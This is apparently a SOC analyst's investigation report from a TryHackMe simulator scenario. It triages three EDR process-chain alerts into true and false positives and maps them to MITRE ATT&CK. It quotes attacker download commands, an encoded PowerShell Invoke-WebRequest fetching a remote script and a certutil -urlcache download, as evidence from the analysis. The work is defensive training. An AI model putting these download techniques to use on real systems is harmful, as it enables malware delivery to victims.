# SOC Simulation — Scenario 02 Investigation Report

## Case Information

- **Case ID:** SIM-02-2026
- **Date:** 2026-12-09
- **Alert Name:** Multiple Suspicious Process Alerts
- **Severity:** Critical
- **Category:** Endpoint / Process
- **Platform:** TryHackMe SOC Simulator

## 1. Alert Overview

EDR generated alerts on anomalous process chains across 3 hosts. Investigated each and prioritized by likelihood of compromise.

## 2. Affected Entities

- **Hosts:** ws-01, ws-02, ws-03
- **Users:** j.doe, m.smith, admin
- **Processes:** `winword.exe`, `powershell.exe`, `cmd.exe`, `certutil.exe`

## 3. Investigation

### Host ws-01

- Chain: `outlook.exe` → `winword.exe` → `powershell.exe -enc <base64>`
- Decoded base64 in CyberChef → `Invoke-WebRequest http://185.x.x.x/p.ps1`
- **Verdict:** TRUE POSITIVE — macro + encoded PowerShell download

### Host ws-02

- Chain: `explorer.exe` → `powershell.exe -WindowStyle Hidden`
- Encoded command decoded → `Get-Process` (benign)
- **Verdict:** FALSE POSITIVE — likely IT admin script

### Host ws-03

- Chain: `winword.exe` → `cmd.exe` → `certutil.exe -urlcache -f http://...`
- Similar to case-002 pattern
- **Verdict:** TRUE POSITIVE — macro + certutil LOLBin

## 4. Findings

- **2 True Positives**, 1 False Positive
- Common pattern: Office document → PowerShell/certutil download
- MITRE ATT&CK:
  - T1566 — Phishing
  - T1059.001 — PowerShell
  - T1105 — Ingress Tool Transfer
  - T1204.002 — Malicious File

## 5. Analysis

Encoded PowerShell is the attacker's favorite:

- Obfuscation bypasses naive AV
- `-enc` / `-EncodedCommand` = must decode
- Certutil as LOLBin bypasses detection

## 6. Final Classification

- **Classification:** 2 True Positives (Malware Execution)
- **Reason:** Clear malicious chains with external downloads

## 7. Lessons Learned

- Always decode encoded PowerShell
- `certutil.exe` downloading from external URL = 99% malicious
- Use baseline to filter benign admin activity

## 8. References

- TryHackMe SOC Simulator
- MITRE ATT&CK T1059.001
- Sigma rule: "Suspicious PowerShell Encoded Command"
